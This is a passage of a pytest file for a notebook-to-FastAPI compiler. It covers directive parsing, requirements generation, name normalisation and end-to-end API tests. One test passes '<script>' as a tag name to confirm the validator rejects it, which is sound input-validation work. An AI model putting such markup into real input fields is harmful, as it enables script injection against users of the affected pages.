    assert _extract_explicit_requirements(code_cells) == ["somepkg==1.0"]


def test_extract_explicit_requirements_allows_unrelated_packages():

    code_cells = [
        "# notebook-to-api: requires numpy==1.24.0\n"
        "# notebook-to-api: requires pandas==2.0.0\n"
    ]

    assert _extract_explicit_requirements(code_cells) == [
        "numpy==1.24.0", "pandas==2.0.0",
    ]


def test_extract_explicit_requirements_does_not_false_flag_two_unrelated_vcs_specs():
    """_explicit_requirement_package_name has no reliable way to name a
    bare VCS/URL spec with no "name @ " prefix (see its own docstring) --
    two such specs must never be treated as conflicting just because
    neither can be named, the same "no reliable name, so no comparison"
    reasoning that function's own None return already establishes for
    resolve_requirements' identical auto-detected-conflict check.
    """

    code_cells = [
        "# notebook-to-api: requires git+https://example.com/one.git\n"
        "# notebook-to-api: requires git+https://example.com/two.git\n"
    ]

    assert _extract_explicit_requirements(code_cells) == [
        "git+https://example.com/one.git",
        "git+https://example.com/two.git",
    ]


def test_explicit_requirement_package_name_returns_none_for_a_bare_vcs_url():
    """Confirmed exploitable before this: "[A-Za-z0-9._-]*" alone had no
    reason to stop before "git+https://...write.git"'s own "+", so it
    silently captured "git" as though that were the actual package name
    -- indistinguishable from a real, unrelated package literally named
    "git".
    """

    assert _explicit_requirement_package_name(
        "git+https://example.com/pkg.git"
    ) is None


def test_explicit_requirement_package_name_handles_every_pep_508_continuation():

    assert _explicit_requirement_package_name("requests") == "requests"
    assert _explicit_requirement_package_name("somepkg[extra]==1.2.3") == "somepkg"
    assert _explicit_requirement_package_name("somepkg>=1.0") == "somepkg"
    assert _explicit_requirement_package_name("somepkg~=1.0") == "somepkg"
    assert _explicit_requirement_package_name("somepkg!=1.0") == "somepkg"
    assert _explicit_requirement_package_name(
        'somepkg;python_version<"3.11"'
    ) == "somepkg"
    assert _explicit_requirement_package_name(
        "my-private-pkg @ git+https://example.com/pkg.git"
    ) == "my-private-pkg"


def test_normalize_distribution_name_folds_case():

    assert _normalize_distribution_name("NumPy") == "numpy"
    assert _normalize_distribution_name("numpy") == "numpy"
    assert _normalize_distribution_name("nUmPy") == "numpy"


def test_normalize_distribution_name_collapses_separator_runs_to_a_single_hyphen():
    """PEP 503: PyPI normalizes any run of "-"/"_"/"." in a project name
    to a single "-" -- "python-dateutil", "python_dateutil", and
    "python.dateutil" (or any mix, including a run like "a--b"/"a_.-b")
    are all the identical distribution to pip.
    """

    assert _normalize_distribution_name("python-dateutil") == "python-dateutil"
    assert _normalize_distribution_name("python_dateutil") == "python-dateutil"
    assert _normalize_distribution_name("python.dateutil") == "python-dateutil"
    assert _normalize_distribution_name("Python_Date-Util") == "python-date-util"
    assert _normalize_distribution_name("zope.interface") == "zope-interface"
    assert _normalize_distribution_name("a--b__c..d") == "a-b-c-d"


def test_extract_excluded_imports_finds_a_directive_in_a_cell():

    code_cells = [
        "# notebook-to-api: exclude pytest\n"
        "import pandas\n"
    ]

    assert _extract_excluded_imports(code_cells) == {"pytest"}


def test_extract_excluded_imports_finds_a_directive_indented_inside_a_function():

    code_cells = [
        "def f() -> int:\n"
        "    # notebook-to-api: exclude debug_only_pkg\n"
        "    return 1\n"
    ]

    assert _extract_excluded_imports(code_cells) == {"debug_only_pkg"}


def test_extract_excluded_imports_collects_several_across_cells():

    code_cells = [
        "# notebook-to-api: exclude pytest\n",
        "# notebook-to-api: exclude ipdb\n",
    ]

    assert _extract_excluded_imports(code_cells) == {"pytest", "ipdb"}


def test_extract_excluded_imports_ignores_an_unrelated_comment():

    code_cells = [
        "# this notebook-to-api project should exclude nothing\n"
        "import pandas\n"
    ]

    assert _extract_excluded_imports(code_cells) == set()


def test_extract_excluded_imports_returns_an_empty_set_with_no_directives():

    code_cells = ["import pandas\n\ndef f() -> int:\n    return 1\n"]

    assert _extract_excluded_imports(code_cells) == set()


def test_extract_excluded_imports_ignores_a_directive_inside_a_docstring():

    code_cells = [
        "def compute(x):\n"
        '    """\n'
        "    # notebook-to-api: exclude pandas\n"
        '    """\n'
        "    import pandas\n"
        "    return x\n"
    ]

    assert _extract_excluded_imports(code_cells) == set()


def test_lines_inside_multiline_strings_falls_back_to_empty_on_unterminated_bracket():
    """A genuinely malformed cell (an unclosed bracket at EOF) must never
    crash any of the three directive-extraction functions this feeds --
    falls back to this function's own previous, unprotected behavior
    (protecting nothing), leaving is_parseable_python (ast_parser.py) to
    reject the cell outright afterward, the same fallback stance
    _lines_unsafe_for_magic_detection (backend/parser/notebook_parser.py)
    already takes for the identical "can't tokenize, don't crash" case.
    """

    from backend.compiler import _lines_inside_multiline_strings

    source = "total = (\n    a\n"

    assert _lines_inside_multiline_strings(source) == set()


def test_extract_third_party_imports_omits_an_excluded_import():

    code_cells = [
        "# notebook-to-api: exclude pytest\n"
        "import pytest\n"
        "import pandas\n"
    ]

    imports = extract_third_party_imports(code_cells)

    assert "pandas" in imports
    assert "pytest" not in imports


def test_extract_third_party_imports_keeps_a_non_excluded_import():

    code_cells = ["import pandas\n"]

    assert extract_third_party_imports(code_cells) == ["pandas"]


def test_compile_notebook_excludes_a_directive_named_import_from_requirements_txt(
    tmp_path
):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: exclude nbformat\n"
            "import nbformat\n\n"
            "def f() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")

    assert "nbformat" not in requirements
    assert any(
        line.startswith("fastapi==") for line in requirements.splitlines()
    )


def test_compile_notebook_writes_an_explicit_requirement_directive_to_requirements_txt(
    tmp_path
):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: requires opencv-python-headless==4.9.0.80\n"
            "\n"
            "def f() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = set(requirements.split())

    assert "opencv-python-headless==4.9.0.80" in lines


def test_compile_notebook_explicit_requirement_coexists_with_auto_detected_ones(
    tmp_path
):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: requires my-private-pkg @ git+https://example.com/pkg.git\n"
            "import nbformat\n\n"
            "def f() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = requirements.splitlines()

    assert "my-private-pkg @ git+https://example.com/pkg.git" in lines
    assert any(line.startswith("nbformat==") for line in lines)
    assert any(line.startswith("fastapi==") for line in lines)


def test_compile_notebook_without_any_directive_behaves_as_before(tmp_path):
    """Preserves the previous, still-default behavior -- a notebook with
    no "# notebook-to-api: requires ..." comment compiles exactly as it
    always has.

    Uses nbformat as the auto-detected import -- see
    test_requirements_pins_a_notebook_dependency_installed_in_this_environment's
    own docstring above for why this can't be pandas: it isn't listed in
    the project's requirements.txt, so it's absent in a clean CI install.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "import nbformat\n\ndef f() -> int:\n    return 1\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    requirements = (output_dir / "requirements.txt").read_text(encoding="utf-8")
    lines = requirements.split()

    assert any(line.startswith("nbformat==") for line in lines)
    assert any(line.startswith("fastapi==") for line in lines)


def test_extract_timeout_overrides_reads_the_directive_above_a_def():
    """Confirmed missing before this feature: there was no per-function
    way to set a synchronous endpoint's request timeout."""
    from backend.compiler import _extract_timeout_overrides

    cells = [
        "# notebook-to-api: timeout 30\ndef report(a: int) -> int:\n    return a\n",
        # Stacked above another directive, with a blank line.
        "# notebook-to-api: timeout 0\n\n# notebook-to-api: deprecated\n"
        "async def fit(a: int) -> int:\n    return a\n",
        "def plain(a: int) -> int:\n    return a\n",
        # Not directly above a def -- ignored.
        "# notebook-to-api: timeout 5\nx = 1\ndef later(a: int) -> int:\n    return a\n",
    ]

    assert _extract_timeout_overrides(cells) == {"report": 30, "fit": 0}


def test_compile_applies_the_timeout_directive_to_that_endpoint_only(tmp_path):
    notebook = nbformat.v4.new_notebook()
    notebook.cells = [nbformat.v4.new_code_cell(
        "# notebook-to-api: timeout 7\ndef slow(a: int) -> int:\n    return a\n\n"
        "def fast(a: int) -> int:\n    return a\n"
    )]
    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    compile_notebook(str(notebook_path), str(tmp_path / "generated"))

    app_source = (tmp_path / "generated" / "app.py").read_text(encoding="utf-8")
    assert "functools.partial(notebook_module.slow, req.a), is_async=False, timeout=7)" in app_source
    assert "functools.partial(notebook_module.fast, req.a), is_async=False)" in app_source


def test_extract_rate_limit_overrides_reads_stacked_directives_and_ignores_zero():
    from backend.compiler import _extract_rate_limit_overrides

    cells = [
        "# notebook-to-api: rate-limit 5\n# notebook-to-api: timeout 3\ndef predict(x):\n    return x\n",
        "# notebook-to-api: rate-limit 0\nasync def train():\n    return 1\n",
        "def free():\n    return 2\n",
    ]

    assert _extract_rate_limit_overrides(cells) == {"predict": 5}


def test_extract_cache_overrides_reads_stacked_directives_and_ignores_zero():
    from backend.compiler import _extract_cache_overrides

    cells = [
        "# notebook-to-api: timeout 3\n# notebook-to-api: cache 30\ndef lookup(x):\n    return x\n",
        "# notebook-to-api: cache 0\ndef fresh():\n    return 1\n",
        "# notebook-to-api: rate-limit 2\ndef other():\n    return 2\n",
    ]

    assert _extract_cache_overrides(cells) == {"lookup": 30}


def test_extract_tag_overrides_reads_stacked_directives_and_rejects_bad_names():
    from backend.compiler import _extract_tag_overrides

    cells = [
        "# notebook-to-api: tag Inference\n# notebook-to-api: cache 5\ndef score(x):\n    return x\n",
        "# notebook-to-api: tag Model Ops_v2\nasync def train_fast():\n    return 1\n",
        "# notebook-to-api: tag <script>\ndef bad():\n    return 2\n",
        "def plain():\n    return 3\n",
    ]

    assert _extract_tag_overrides(cells) == {"score": "Inference", "train_fast": "Model Ops_v2"}


def test_find_unrecognized_directives_flags_only_unknown_names():
    from backend.compiler import _find_unrecognized_directives

    cells = [
        "# notebook-to-api: cache 5\n# notebook-to-api: rate-limit 2\n"
        "# notebook-to-api: deprecated: old\n# notebook-to-api: requires numpy\n"
        "# notebook-to-api: apt-requires git\n# notebook-to-api: exclude os\n"
        "# notebook-to-api: private\n# notebook-to-api: background\n"
        "# notebook-to-api: sync\n# notebook-to-api: timeout 3\n"
        "# notebook-to-api: tag Math\ndef ok():\n    pass\n",
        "  # notebook-to-api: cahce 60\ndef a():\n    pass\n",
        "# notebook-to-api: Private\n# regular comment\n# notebook-to-api:\n",
    ]

    assert _find_unrecognized_directives(cells) == [
        {"directive": "cahce", "line": "# notebook-to-api: cahce 60"},
        {"directive": "Private", "line": "# notebook-to-api: Private"},
    ]
    assert _find_unrecognized_directives([]) == []


def test_find_unrecognized_directives_flags_malformed_arguments_of_real_directives():
    from backend.compiler import _find_unrecognized_directives

    cells = [
        "# notebook-to-api: cache abc\ndef a():\n    pass\n"
        "# notebook-to-api: timeout\ndef b():\n    pass\n"
        "# notebook-to-api: rate-limit -5\ndef c():\n    pass\n"
        "# notebook-to-api: tag Bad!Name\ndef d():\n    pass\n"
        "# notebook-to-api: private now\ndef e():\n    pass\n",
        # Well-formed -- never flagged, trailing whitespace included.
        "# notebook-to-api: cache 30  \ndef f():\n    pass\n"
        "# notebook-to-api: tag My Tag-2\ndef g():\n    pass\n"
        "# notebook-to-api: timeout 0\n# notebook-to-api: sync\ndef h():\n    pass\n",
    ]

    assert [(item["directive"], item["line"]) for item in _find_unrecognized_directives(cells)] == [
        ("cache", "# notebook-to-api: cache abc"),
        ("timeout", "# notebook-to-api: timeout"),
        ("rate-limit", "# notebook-to-api: rate-limit -5"),
        ("tag", "# notebook-to-api: tag Bad!Name"),
        ("private", "# notebook-to-api: private now"),
    ]


def test_compiler_pipeline_tasks_record_their_endpoint_and_list_filters_by_it(tmp_path):
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code",
                "execution_count": None,
                "metadata": {},
                "outputs": [],
                "source": (
                    "# notebook-to-api: background\n"
                    "def alpha(x: int) -> int:\n    return x\n\n"
                    "# notebook-to-api: background\n"
                    "def beta(x: int) -> int:\n    return x\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

alpha_id = client.post("/alpha", json={{"x": 1}}, headers=headers).json()["task_id"]
client.post("/beta", json={{"x": 2}}, headers=headers)
client.post("/beta", json={{"x": 3}}, headers=headers)

everything = client.get("/tasks", headers=headers).json()
assert everything["matching_tasks"] == 3, everything
assert everything["tasks"][alpha_id]["endpoint"] == "/alpha", everything

only_alpha = client.get("/tasks", params={{"endpoint": "/alpha"}}, headers=headers).json()
assert list(only_alpha["tasks"]) == [alpha_id], only_alpha

only_beta = client.get("/tasks", params={{"endpoint": "/beta"}}, headers=headers).json()
assert only_beta["matching_tasks"] == 2, only_beta

none = client.get("/tasks", params={{"endpoint": "/missing"}}, headers=headers).json()
assert none["matching_tasks"] == 0 and none["tasks"] == {{}}, none

print("TASK_ENDPOINT_FILTER_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TASK_ENDPOINT_FILTER_E2E_OK" in proc.stdout


def test_compiler_pipeline_task_purge_endpoints_can_target_one_endpoint(tmp_path):
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code",
                "execution_count": None,
                "metadata": {},
                "outputs": [],
                "source": (
                    "# notebook-to-api: background\n"
                    "def alpha(x: int) -> int:\n    return x\n\n"
                    "# notebook-to-api: background\n"
                    "def beta(x: int) -> int:\n    return x\n\n"
                    "# notebook-to-api: background\n"
                    "def boom(x: int) -> int:\n    raise RuntimeError('nope')\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys
import time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

for name in ("alpha", "beta", "beta", "boom", "boom"):
    assert client.post("/" + name, json={{"x": 1}}, headers=headers).status_code == 200

deadline = time.time() + 10
while client.get("/tasks", params={{"status": "processing"}}, headers=headers).json()["matching_tasks"]:
    assert time.time() < deadline, "tasks never finished"
    time.sleep(0.02)

# The bare function name works like GET /tasks' route form.
assert client.get("/tasks", params={{"endpoint": "beta"}}, headers=headers).json()["matching_tasks"] == 2

# Only beta's completed tasks are purged; alpha's survive.
purged = client.delete("/tasks/completed", params={{"endpoint": "/beta"}}, headers=headers).json()
assert purged["deleted"] == 2, purged
assert purged["remaining_tasks"] == 3, purged
assert client.get("/tasks", params={{"endpoint": "/alpha"}}, headers=headers).json()["matching_tasks"] == 1

# A different endpoint's failed tasks are untouched by a scoped purge.
assert client.delete("/tasks/failed", params={{"endpoint": "alpha"}}, headers=headers).json()["deleted"] == 0
failed = client.delete("/tasks/failed", params={{"endpoint": "boom"}}, headers=headers).json()
assert failed["deleted"] == 2, failed
assert failed["remaining_tasks"] == 1, failed

# Unscoped behavior is unchanged.
assert client.delete("/tasks/completed", headers=headers).json()["deleted"] == 1
assert client.get("/tasks", headers=headers).json()["matching_tasks"] == 0

print("TASK_PURGE_ENDPOINT_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "TASK_PURGE_ENDPOINT_E2E_OK" in proc.stdout


def test_compiler_pipeline_numpy_pandas_and_nan_results_are_returned_as_plain_json(tmp_path):
    """Confirmed before this: a sync function returning a numpy value/array
    or a DataFrame got a 500 "not JSON-serializable", and a float NaN
    crashed response serialization with a bare "Internal Server Error"."""
    pytest.importorskip("numpy")
    pytest.importorskip("pandas")

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code",
                "execution_count": None,
                "metadata": {},
                "outputs": [],
                "source": (
                    "import numpy as np\n"
                    "import pandas as pd\n"
                    "def frame(n: int):\n"
                    "    return pd.DataFrame({'a': list(range(n)), 'b': [float('nan')] * n})\n\n"
                    "def array(n: int):\n    return np.arange(n)\n\n"
                    "def scalar(n: int):\n    return np.int64(n)\n\n"
                    "def not_a_number(n: int):\n    return {'mean': float('nan'), 'top': float('inf'), 'ok': 1.5}\n\n"
                    "def plain(n: int):\n    return [n, 'x', None]\n\n"
                    "# notebook-to-api: background\n"
                    "def train_array(n: int):\n    return np.arange(n)\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys
import time

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name):
    response = client.post("/" + name, json={{"n": 2}}, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("frame") == [{{"a": 0, "b": None}}, {{"a": 1, "b": None}}]
assert call("array") == [0, 1]
assert call("scalar") == 2
assert call("not_a_number") == {{"mean": None, "top": None, "ok": 1.5}}
# Ordinary results are untouched.
assert call("plain") == [2, "x", None]

# A background task's stored result is normalized the same way.
task_id = client.post("/train_array", json={{"n": 3}}, headers=headers).json()["task_id"]
deadline = time.time() + 10
while True:
    task = client.get("/tasks/" + task_id, headers=headers).json()
    if task["status"] != "processing":
        break
    assert time.time() < deadline, "task never finished"
    time.sleep(0.02)
assert task["status"] == "completed" and task["result"] == [0, 1, 2], task

print("JSON_SAFE_RESULTS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "JSON_SAFE_RESULTS_E2E_OK" in proc.stdout


def test_array_like_kind_detects_numpy_and_pandas_annotations():
    from backend.generator.api_generator import _array_like_kind

    assert _array_like_kind("np.ndarray") == "ndarray"
    assert _array_like_kind("numpy.ndarray") == "ndarray"
    assert _array_like_kind("npt.NDArray[np.float64]") == "ndarray"
    assert _array_like_kind("NDArray") == "ndarray"
    assert _array_like_kind("pd.DataFrame") == "dataframe"
    assert _array_like_kind("pandas.Series") == "series"
    assert _array_like_kind("Optional[pd.DataFrame]") == "dataframe"
    assert _array_like_kind("pd.Series | None") == "series"
    # Not array-like, or not attributable to numpy/pandas.
    for other in ("int", "list[float]", "Optional[int]", "mylib.DataFrame", "DataFrame", "int | str", None, ""):
        assert _array_like_kind(other) is None, other


def test_compiler_pipeline_numpy_and_pandas_parameters_are_accepted_as_json(tmp_path):
    """Confirmed before this: a function annotated np.ndarray / pd.DataFrame /
    pd.Series crashed the *whole* generated app at import with a
    PydanticSchemaGenerationError, taking every endpoint down with it."""
    pytest.importorskip("numpy")
    pytest.importorskip("pandas")

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code",
                "execution_count": None,
                "metadata": {},
                "outputs": [],
                "source": (
                    "import numpy as np\n"
                    "import pandas as pd\n"
                    "from typing import Optional\n"
                    "def total(arr: np.ndarray, k: float = 1.0) -> float:\n"
                    "    return float(arr.sum() * k)\n\n"
                    "def columns(df: pd.DataFrame) -> list:\n"
                    "    return list(df.columns)\n\n"
                    "def first(series: pd.Series) -> float:\n"
                    "    return float(series.iloc[0])\n\n"
                    "def head(df: Optional[pd.DataFrame] = None, n: int = 1) -> pd.DataFrame:\n"
                    "    return (df if df is not None else pd.DataFrame({'a': [1, 2]})).head(n)\n\n"
                    "def plain(values: list[float]) -> float:\n"
                    "    return sum(values)\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name, body, status=200):
    response = client.post("/" + name, json=body, headers=headers)
    assert response.status_code == status, (name, response.status_code, response.text)
    return response.json()

assert call("total", {{"arr": [1, 2, 3], "k": 2}})["result"] == 12.0
assert call("columns", {{"df": [{{"a": 1, "b": 2}}]}})["result"] == ["a", "b"]
assert call("columns", {{"df": {{"x": [1], "y": [2]}}}})["result"] == ["x", "y"]
assert call("first", {{"series": [5, 6]}})["result"] == 5.0
assert call("head", {{"df": [{{"a": 5}}, {{"a": 6}}], "n": 1}})["result"] == [{{"a": 5}}]
assert call("head", {{}})["result"] == [{{"a": 1}}]
assert call("plain", {{"values": [1, 2]}})["result"] == 3.0

# A value that can't become the annotated type is the caller's error.
detail = call("total", {{"arr": [[1, 2], [3]]}}, status=422)["detail"]
assert "ndarray" in detail, detail

assert client.get("/openapi.json").status_code == 200
print("ARRAY_PARAMS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "ARRAY_PARAMS_E2E_OK" in proc.stdout


def test_typing_exports_exclude_the_io_and_re_pseudo_modules():
    """`io.BytesIO` / `re.Pattern` annotations were being imported from
    typing because dir(typing) lists the deprecated `io`/`re` shims."""
    from backend.generator.api_generator import _TYPING_EXPORTS

    assert "io" not in _TYPING_EXPORTS and "re" not in _TYPING_EXPORTS
    assert {"Optional", "List", "Dict", "Any", "Literal", "Annotated"} <= _TYPING_EXPORTS


def test_compiler_pipeline_unmodelable_parameter_types_no_longer_crash_the_app(tmp_path):
    """Confirmed before this: a parameter typed np.float64, pd.Timestamp, a
    plain notebook class, or io.BytesIO crashed the *entire* generated app
    at import (PydanticSchemaGenerationError / a bad `from typing import`),
    so every other endpoint in the notebook went down with it."""
    pytest.importorskip("numpy")
    pytest.importorskip("pandas")

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [{
                "cell_type": "code",
                "execution_count": None,
                "metadata": {},
                "outputs": [],
                "source": (
                    "import io\n"
                    "import numpy as np\n"
                    "import pandas as pd\n"
                    "from enum import Enum\n"
                    "class Mode(Enum):\n    FAST = 'fast'\n    SLOW = 'slow'\n\n"
                    "class Model:\n    pass\n\n"
                    "def scalar(x: np.float64) -> float:\n    return float(x) * 2\n\n"
                    "def when(ts: pd.Timestamp) -> str:\n    return str(ts)\n\n"
                    "def custom(m: Model) -> int:\n    return 1\n\n"
                    "def buffer(b: io.BytesIO) -> int:\n    return 1\n\n"
                    "def picks(mode: Mode = Mode.FAST) -> str:\n    return mode.value\n\n"
                    "def healthy(n: int) -> int:\n    return n + 1\n"
                ),
            }],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

def call(name, body):
    response = client.post("/" + name, json=body, headers=headers)
    assert response.status_code == 200, (name, response.status_code, response.text)
    return response.json()["result"]

assert call("scalar", {{"x": 1.5}}) == 3.0
assert call("when", {{"ts": "2024-01-02"}}) == "2024-01-02 00:00:00"  # a real Timestamp
assert call("custom", {{"m": {{"a": 1}}}}) == 1
assert call("buffer", {{"b": "abc"}}) == 1
# Types Pydantic *can* model are left exactly as they were: an Enum still
# validates, rather than silently degrading to Any.
assert call("picks", {{}}) == "fast"
assert call("picks", {{"mode": "slow"}}) == "slow"
assert client.post("/picks", json={{"mode": "nope"}}, headers=headers).status_code == 422
assert call("healthy", {{"n": 1}}) == 2
assert client.get("/openapi.json").status_code == 200
print("UNMODELABLE_TYPES_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "UNMODELABLE_TYPES_E2E_OK" in proc.stdout


def test_jupyter_builtin_prelude_stubs_only_undefined_display_and_get_ipython():
    from backend.compiler import _jupyter_builtin_prelude

    both = _jupyter_builtin_prelude("display(1)\nif get_ipython() is not None:\n    pass\n")
    assert "def display(" in both and "def get_ipython(" in both

    only_display = _jupyter_builtin_prelude("display(1)\n")
    assert "def display(" in only_display and "get_ipython" not in only_display

    # Unused, imported, defined, or shadowed by the notebook itself -> untouched.
    assert _jupyter_builtin_prelude("x = 1\n") == ""
    assert _jupyter_builtin_prelude("from IPython.display import display\ndisplay(1)\n") == ""
    assert _jupyter_builtin_prelude("def display(x):\n    pass\ndisplay(1)\n") == ""
    assert _jupyter_builtin_prelude("get_ipython = lambda: 1\nget_ipython()\n") == ""
    # Unparseable code is skipped.
    assert _jupyter_builtin_prelude("def broken(:\n") == ""


def test_compiler_pipeline_top_level_display_and_get_ipython_no_longer_crash_the_app(tmp_path):
    """Confirmed before this: a notebook calling display(...) or
    get_ipython() at top level raised NameError when the compiled app
    imported its runtime module, taking every endpoint down."""
    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps({
            "nbformat": 4,
            "nbformat_minor": 5,
            "metadata": {},
            "cells": [
                {
                    "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                    "source": (
                        "FACTOR = 3\n"
                        "display(FACTOR)\n"
                        "IN_JUPYTER = get_ipython() is not None\n"
                    ),
                },
                {
                    "cell_type": "code", "execution_count": None, "metadata": {}, "outputs": [],
                    "source": (
                        "def scale(x: int) -> int:\n    return x * FACTOR\n\n"
                        "def in_jupyter() -> bool:\n    return IN_JUPYTER\n"
                    ),
                },
            ],
        }),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

assert client.post("/scale", json={{"x": 2}}, headers=headers).json() == {{"result": 6}}
# get_ipython() answers "not under IPython", so such guards take their other branch.
assert client.post("/in_jupyter", json={{}}, headers=headers).json() == {{"result": False}}
print("JUPYTER_BUILTINS_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "JUPYTER_BUILTINS_E2E_OK" in proc.stdout


def test_distribution_name_for_import_maps_pylab_to_matplotlib(monkeypatch):
    """`from pylab import *` is matplotlib's own bundled module: before this,
    requirements.txt got the unrelated PyPI name "pylab" instead."""
    from backend import compiler as compiler_module

    monkeypatch.setattr(compiler_module, "_installed_packages_distributions", lambda: {})

    assert compiler_module.distribution_name_for_import("pylab") == "matplotlib"


def test_distribution_name_for_import_maps_well_known_aliases_when_not_installed(monkeypatch):
    """Confirmed before this: with the package not installed on the compiling
    host, `import sklearn` became "sklearn" in requirements.txt (a deprecated
    stub that makes pip fail) and `import PIL`/`cv2`/`bs4` names that don't
    exist on PyPI -- failing every docker build."""
    from backend import compiler as compiler_module

    monkeypatch.setattr(compiler_module, "_installed_packages_distributions", lambda: {})

    expected = {
        "sklearn": "scikit-learn",
